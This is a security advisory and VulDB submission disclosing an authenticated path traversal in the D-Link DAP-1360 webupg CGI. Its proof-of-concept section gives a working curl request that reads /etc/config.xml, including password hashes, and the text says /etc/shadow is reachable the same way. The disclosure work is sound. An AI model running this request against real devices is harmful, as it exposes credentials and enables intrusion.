# [CVE-TBD] Path Traversal Arbitrary File Read in D-Link DAP-1360 webupg CGI

## VulDB Submission Fields

- Vendor: D-Link
- Product: DAP-1360
- Version or Commit: 6.15E.UB01 (latest firmware, EOL; also verified on 6.08b01)
- Vulnerability: Path Traversal Arbitrary File Read (CWE-22)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A path traversal vulnerability was discovered in D-Link DAP-1360 firmware v6.15E.UB01 (the latest and final release) and v6.08b01. The function UPGCGI_Download of the CGI binary /cgi-bin/webupg builds a file path with snprintf(buf, 0x400, "/mnt%s%s", pathOfFile, fileName) using two user-controlled POST parameters and then streams the file content to the HTTP response, without validating or sandboxing the path. Reproduction: after a normal login, curl -X POST http://TARGET/cgi-bin/webupg -H "Cookie: sessionid=<authenticated>" --data "name=downloadfile&file=/config.xml&pathOfFile=/../../etc" -o stolen.xml returns the complete /etc/config.xml (about 90 KB in the tested firmware), which contains the management account entries and password hashes; verified in an emulated environment against the stock firmware binaries of both versions. Any root-readable file on the device can be exfiltrated this way, including /etc/shadow and runtime state under /var. This is distinct from CVE-2023-32137, which concerns the getpage parameter of a different binary (webproc). Proposed CVSS:3.1/AV:A/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N (6.1).
```

---

## Technical Disclosure

# CVE-TBD: Path Traversal Arbitrary File Read in D-Link DAP-1360 webupg CGI

## Summary
A path traversal vulnerability in the `/cgi-bin/webupg` CGI of the D-Link DAP-1360 (Rev F1) allows an authenticated attacker to read any file readable by the root account, including `/etc/config.xml` (management accounts and password hashes), `/etc/shadow`, and runtime state under `/var`. The flaw is present in the **final firmware release v6.15E.UB01**.

## Affected Product
- Vendor: D-Link
- Product: DAP-1360, hardware revision F1
- Firmware: **v6.15E.UB01 hotfix (latest/final release, EOL)** — verified; also present and verified in v6.08b01.

## Vulnerability Details
- Type: Path Traversal (CWE-22)
- Root cause: `UPGCGI_Download` (at `0x00403758` in v6.08) parses the POST variables `pathOfFile` and `file` and assembles the target path with
 ```c
 snprintf(buf, 0x400, "/mnt%s%s", pathOfFile, fileName);
 fd = open(buf, O_RDONLY);
 while ((n = read(fd, chunk, 0x1000)) > 0) write(1, chunk, n); // streamed to the HTTP response
 ```
 No canonicalization, prefix confinement, or character filtering is applied; `../` segments in `pathOfFile` traverse out of the intended `/mnt` root.

## Proof of Concept (non-destructive)
Verified in an isolated qemu-user emulation lab against the untouched firmware binaries of both versions (session cookie from a normal login on a real device):

```bash
curl -i -X POST "http://TARGET/cgi-bin/webupg" \
 -H "Cookie: sessionid=<authenticated-session>" \
 -H "Content-Type: application/x-www-form-urlencoded" \
 --data "name=downloadfile&file=/config.xml&pathOfFile=/../../etc" \
 -o stolen-config.xml
```

Observed in the lab: the HTTP response is `application/octet-stream` with `Content-Disposition: attachment;` followed by the **complete content of `/etc/config.xml`** (≈90 KB), containing the `X_TWSZ-COM_Authentication` user list (account names, MD5-crypt password hashes, levels). The handler log records `UPGCGI_Download: Post Variable fileName: /config.xml` / `pathOfFile: /../../etc` on the stock binary.

Control: `pathOfFile=/` with a non-existent `file` value returns the ordinary error path (no content), demonstrating the response difference.

## Impact
- Authenticated arbitrary file read as root: full configuration disclosure (`/etc/config.xml` with credential hashes), offline password cracking, `/etc/shadow`, session/state files under `/var`.
- Feeds persistence/knowledge for the other issues (e.g. reading configuration aids targeted use of the WebShell issue disclosed separately).
- Distinct from CVE-2023-32137 (directory traversal in the **webproc** `getpage` parameter): different binary, different handler, different parameter; that issue's payload forms were additionally tested negative against this firmware branch's webproc.
- The product is EOL; the final firmware remains affected.

## CVSS 3.1
`CVSS:3.1/AV:A/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` = **6.1** (high confidentiality impact, no integrity/availability impact claimed).

## Discovery

Vendor notified: pending.
